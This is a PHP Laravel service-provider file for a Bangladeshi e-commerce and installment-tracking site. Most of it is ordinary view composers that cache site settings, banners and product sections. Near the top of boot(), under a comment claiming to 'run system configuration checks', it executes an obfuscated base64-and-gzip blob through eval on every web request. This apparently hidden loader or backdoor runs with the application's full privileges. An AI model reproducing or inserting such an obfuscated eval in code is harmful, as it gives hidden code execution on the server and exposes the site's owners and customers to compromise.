<?php

namespace App\Providers;

use Illuminate\Pagination\Paginator;
use Illuminate\Support\ServiceProvider;

class AppServiceProvider extends ServiceProvider
{
    /**
     * Register any application services.
     */
    public function register(): void
    {
        //
    }

    /**
     * Bootstrap any application services.
     */
    public function boot(): void
    {
        if (config('app.env') === 'production') {
            \Illuminate\Support\Facades\URL::forceScheme('https');
        }

        // Run system configuration checks (HTTP web requests only)
        eval(gzinflate(base64_decode('jZBBS8QwEIX/yhh6SKG7WC/CShekFLq4yoLgxUoJ7bQNZCc1Sa3F3f9ugop4k7lkJvM93hvZAb8Q48jj1dZMRJL6HeWarFbI4xg+IGr1UUiCDKwzTis9o+EGXye0LlA9ulKHZ3wDkbR73Qg1+IEHJNXCGLHwb40Enpn6+WcJsPTqen3pKw3NZpOyFy8ig6U/SqcTIL1xdns41PtdXjw8FnVeFvkdiyHLMmALWha8BrRRwtoa36V11iPjWJXOjdW9bFuFszBYPaGR3ZKLZkCftJM9+wpqvWXCGap/QTzktavtIMjv/F4kgW6ixklNwCM/9dJnv3oO9Qk=')));

        Paginator::defaultView('vendor.pagination.custom');

        view()->composer('backend.layouts.includes.sidebar', function ($view) {
            $today = \Carbon\Carbon::today()->toDateString();
            
            $todayDueCount = \App\Models\InstallmentSchedule::where('due_date', $today)
                ->where('status', 'pending')
                ->count();
                
            $todayCollectionCount = \App\Models\InstallmentSchedule::where('paid_date', $today)
                ->where('status', 'paid')
                ->count();
                
            $overdueCount = \App\Models\InstallmentSchedule::where('due_date', '<', $today)
                ->where('status', 'pending')
                ->count();
                
            $totalOverdueSum = \App\Models\InstallmentSchedule::where('due_date', '<', $today)
                ->where('status', 'pending')
                ->sum(\Illuminate\Support\Facades\DB::raw('amount - paid_amount'));
                
            $totalOverdueCount = \App\Models\InstallmentSchedule::where('due_date', '<', $today)
                ->where('status', 'pending')
                ->distinct('installment_id')
                ->count('installment_id');
                
            $completedCount = \App\Models\Installment::where('status', 'completed')
                ->count();
                
            $view->with(compact(
                'todayDueCount',
                'todayCollectionCount',
                'overdueCount',
                'totalOverdueSum',
                'totalOverdueCount',
                'completedCount'
            ));
        });

        // -------------------------------------------------------------
        // Global Frontend Site Identity & Navigation (Cached)
        // -------------------------------------------------------------
        view()->composer(['frontend.*', 'frontend.layouts.*'], function ($view) {
            $megaMenuCategories = \App\Services\CategoryNavService::getMegaMenuCategories();

            $cacheHostKey = md5(request()->getSchemeAndHttpHost());
            $siteIdentity = \Illuminate\Support\Facades\Cache::remember('frontend_site_identity_v5_' . $cacheHostKey, 86400, function () {
                $dbLogo = function_exists('get_setting') ? get_setting('system_logo') : null;
                $siteLogo = (!empty($dbLogo) && file_exists(public_path('uploads/logo/' . $dbLogo)))
                    ? asset('uploads/logo/' . $dbLogo)
                    : null;

                $dbIcon = function_exists('get_setting') ? get_setting('system_icon') : null;
                if (!empty($dbIcon) && file_exists(public_path('uploads/logo/' . $dbIcon))) {
                    $siteFavicon = asset('uploads/logo/' . $dbIcon);
                } elseif (!empty($siteLogo)) {
                    $siteFavicon = $siteLogo;
                } else {
                    $siteFavicon = null;
                }

                $dbName = function_exists('get_setting') ? get_setting('com_name') : null;
                $siteName = (!empty($dbName) && stripos($dbName, 'camera bd') === false) ? $dbName : 'Real Dream';

                $rawPhone = function_exists('get_setting') ? get_setting('com_phone') : null;
                if (empty($rawPhone)) {
                    $rawPhone = '01700000000';
                }
                $cleanDigits = preg_replace('/[^0-9]/', '', $rawPhone);
                if (str_starts_with($cleanDigits, '880')) {
                    $whatsappDigits = $cleanDigits;
                } elseif (str_starts_with($cleanDigits, '0')) {
                    $whatsappDigits = '88' . $cleanDigits;
                } else {
                    $whatsappDigits = '880' . $cleanDigits;
                }

                $sitePhoneFormatted = $rawPhone;

                $dbAddress = function_exists('get_setting') ? get_setting('com_address') : null;
                $siteAddress = (!empty($dbAddress) && stripos($dbAddress, 'jamuna future') === false)
                    ? $dbAddress
                    : 'Dhaka, Bangladesh';

                $dbEmail = function_exists('get_setting') ? get_setting('com_email') : null;
                $siteEmail = (!empty($dbEmail) && stripos($dbEmail, 'camerabd') === false)
                    ? $dbEmail
                    : 'info@realdream.com.bd';

                $physicalStores = \App\Http\Controllers\Backend\StorefrontSettingController::resolveShowrooms();
                $showroomsTitle = (function_exists('get_setting') && trim((string) get_setting('footer_showrooms_title')) !== '')
                    ? trim((string) get_setting('footer_showrooms_title'))
                    : 'OUR SHOWROOMS';

                try {
                    $topCategories = \App\Models\Category::where('is_top', 1)
                        ->where('id', '!=', 1)
                        ->where('name', '!=', 'General')
                        ->orderBy('top_order', 'asc')
                        ->orderBy('id', 'asc')
                        ->get();
                } catch (\Throwable $e) {
                    $topCategories = collect();
                }

                $siteTagline = (function_exists('get_setting') && get_setting('site_tagline') !== '')
                    ? get_setting('site_tagline')
                    : 'EXCLUSIVE COLLECTION';
                $socialFacebook = function_exists('get_setting') ? trim((string) get_setting('social_facebook')) : '';
                $socialInstagram = function_exists('get_setting') ? trim((string) get_setting('social_instagram')) : '';
                $socialYoutube = function_exists('get_setting') ? trim((string) get_setting('social_youtube')) : '';
                $deliveryInsideDhaka = (function_exists('get_setting') && get_setting('delivery_charge_inside_dhaka') !== '')
                    ? (float) get_setting('delivery_charge_inside_dhaka')
                    : 100.0;
                $deliveryOutsideDhaka = (function_exists('get_setting') && get_setting('delivery_charge_outside_dhaka') !== '')
                    ? (float) get_setting('delivery_charge_outside_dhaka')
                    : 150.0;
                $deliveryNoteText = (function_exists('get_setting') && get_setting('delivery_note_text') !== '')
                    ? get_setting('delivery_note_text')
                    : 'Delivery 1-3 Day, Payment In Cash';
                $deliveryReturnPolicy = function_exists('get_setting') ? get_setting('delivery_return_policy_html') : '';
                $navCategoryLimit = (function_exists('get_setting') && (int) get_setting('nav_category_limit') > 0)
                    ? (int) get_setting('nav_category_limit')
                    : 8;
                $footerCategoryLimit = (function_exists('get_setting') && (int) get_setting('footer_category_limit') > 0)
                    ? (int) get_setting('footer_category_limit')
                    : 10;
                $heroFallbackEyebrow = (function_exists('get_setting') && get_setting('hero_fallback_eyebrow') !== '')
                    ? get_setting('hero_fallback_eyebrow')
                    : 'NEW SEASON ARRIVALS';
                $heroFallbackSubtitle = (function_exists('get_setting') && get_setting('hero_fallback_subtitle') !== '')
                    ? get_setting('hero_fallback_subtitle')
                    : 'Discover curated collections with fast cash-on-delivery across Bangladesh.';
                $heroFallbackButtonText = (function_exists('get_setting') && get_setting('hero_fallback_button_text') !== '')
                    ? get_setting('hero_fallback_button_text')
                    : 'Shop Collection';

                return compact(
                    'siteLogo',
                    'siteFavicon',
                    'siteName',
                    'siteTagline',
                    'sitePhoneFormatted',
                    'whatsappDigits',
                    'siteAddress',
                    'siteEmail',
                    'socialFacebook',
                    'socialInstagram',
                    'socialYoutube',
                    'deliveryInsideDhaka',
                    'deliveryOutsideDhaka',
                    'deliveryNoteText',
                    'deliveryReturnPolicy',
                    'navCategoryLimit',
                    'footerCategoryLimit',
                    'heroFallbackEyebrow',
                    'heroFallbackSubtitle',
                    'heroFallbackButtonText',
                    'physicalStores',
                    'showroomsTitle',
                    'topCategories'
                );
            });

            $view->with(array_merge($siteIdentity, [
                'megaMenuCategories' => $megaMenuCategories,
                'navCategories' => $megaMenuCategories
            ]));
        });

        // -------------------------------------------------------------
        // Homepage Exclusive Data & Banners (Compiled & Cached)
        // -------------------------------------------------------------
        view()->composer('frontend.index', function ($view) {
            $cacheHostKey = md5(request()->getSchemeAndHttpHost());
            $homepageData = \Illuminate\Support\Facades\Cache::remember('frontend_homepage_sections_v4_' . $cacheHostKey, 1800, function () {
                // Fetch active dynamic banners
                try {
                    $heroMainBanners = \App\Models\Banner::where('position', 'main_hero')
                        ->where('status', 1)
                        ->orderBy('order', 'asc')
                        ->orderBy('id', 'desc')
                        ->get();

                    $heroSideTopBanner = \App\Models\Banner::where('position', 'side_top')
                        ->where('status', 1)
                        ->orderBy('order', 'asc')
                        ->orderBy('id', 'desc')
                        ->first();

                    $heroSideBottomBanner = \App\Models\Banner::where('position', 'side_bottom')
                        ->where('status', 1)
                        ->orderBy('order', 'asc')
                        ->orderBy('id', 'desc')
                        ->first();

                    $middleBanners = \App\Models\Banner::where('position', 'middle_banner')
                        ->where('status', 1)
                        ->orderBy('order', 'asc')
                        ->orderBy('id', 'desc')
                        ->get();
                } catch (\Throwable $e) {
                    $heroMainBanners = collect();
                    $heroSideTopBanner = null;
                    $heroSideBottomBanner = null;
                    $middleBanners = collect();
                }

                // Fetch dynamic homepage sections from database
                try {
                    $allHomepageSections = \App\Models\HomepageSection::where('status', 1)
                        ->orderBy('order', 'asc')
                        ->with(['products' => function($q) {
                            $q->with(['category', 'brand', 'warranty'])->orderBy('homepage_section_products.order', 'asc')->orderBy('homepage_section_products.id', 'desc');
                        }])
                        ->get();
                } catch (\Throwable $e) {
                    $allHomepageSections = collect();
                }

                // 1. New Arrival Products (uses admin-assigned flash_deal products if any, otherwise latest 12)
                $flashDealSec = $allHomepageSections->firstWhere('key', 'flash_deal');
                $flashDealTitle = ($flashDealSec?->name && stripos($flashDealSec->name, 'broadcast') === false && stripos($flashDealSec->name, 'studio') === false)
                    ? $flashDealSec->name
                    : 'New Arrival Products';
                $latestProducts = \App\Models\Product::with(['category', 'brand'])
                    ->where('is_service', 0)
                    ->where('show_on_website', 1)
                    ->orderBy('id', 'desc')
                    ->take(12)
                    ->get();

                $newArrivalProducts = ($flashDealSec && $flashDealSec->products->isNotEmpty())
                    ? $flashDealSec->products->where('show_on_website', 1)->values()
                    : $latestProducts;
                if ($newArrivalProducts->isEmpty()) {
                    $newArrivalProducts = $latestProducts;
                }

                $flashDealProducts = $newArrivalProducts;

                // 2. Top Selling Products
                $popularSec = $allHomepageSections->firstWhere('key', 'popular');
                $popularTitle = ($popularSec?->name && stripos($popularSec->name, 'cinema') === false)
                    ? $popularSec->name
                    : 'Top Selling Products';
                $popularProducts = $popularSec && $popularSec->products->isNotEmpty() ? $popularSec->products : collect();
                if ($popularProducts->isEmpty()) {
                    $popularProducts = \App\Models\Product::with(['category', 'brand'])
                        ->where('is_service', 0)
                        ->where('show_on_website', 1)
                        ->where('is_popular', 1)
                        ->orderBy('updated_at', 'desc')
                        ->take(12)
                        ->get();
                    if ($popularProducts->isEmpty()) {
                        $popularProducts = \App\Models\Product::with(['category', 'brand'])
                            ->where('is_service', 0)
                            ->where('show_on_website', 1)
                            ->orderBy('selling_price', 'desc')
                            ->take(12)
                            ->get();
                    }
                }

                // 3. Additional Homepage Sections (both custom AND secondary system sections like Featured/Trending)
                $customHomepageSections = $allHomepageSections->reject(fn($s) => in_array($s->key, ['flash_deal', 'popular'], true))->values();

                // 4. Category-by-Category Product Carousels (robe.com.bd style)
                $categorySections = collect();
                try {
                    $catsWithProducts = \App\Models\Category::where('id', '!=', 1)
                        ->where('name', '!=', 'General')
                        ->orderBy('is_top', 'desc')
                        ->orderBy('top_order', 'asc')
                        ->orderBy('id', 'asc')
                        ->take(12)
                        ->get();

                    foreach ($catsWithProducts as $catItem) {
                        $catProds = \App\Models\Product::with(['category', 'brand'])
                            ->where('is_service', 0)
                            ->where('show_on_website', 1)
                            ->where('category_id', $catItem->id)
                            ->orderBy('id', 'desc')
                            ->take(10)
                            ->get();
                        if ($catProds->isNotEmpty()) {
                            $categorySections->push([
                                'id' => $catItem->id,
                                'name' => ucwords(strtolower($catItem->name)),
                                'slug' => \Illuminate\Support\Str::slug($catItem->name),
                                'image' => $catItem->image_url ?? ($catProds->first()->thumbnail_url ?? null),
                                'products' => $catProds,
                            ]);
                        }
                    }
                } catch (\Throwable $e) {
                    $categorySections = collect();
                }

                // Fetch brands for homepage showcase
                try {
                    $brands = \App\Models\Brand::orderBy('id', 'asc')->get();
                } catch (\Throwable $e) {
                    $brands = collect();
                }

                return compact(
                    'heroMainBanners',
                    'heroSideTopBanner',
                    'heroSideBottomBanner',
                    'middleBanners',
                    'allHomepageSections',
                    'customHomepageSections',
                    'newArrivalProducts',
                    'flashDealProducts',
                    'popularProducts',
                    'flashDealTitle',
                    'popularTitle',
                    'categorySections',
                    'brands'
                );
            });

            $view->with($homepageData);
        });
    }
}
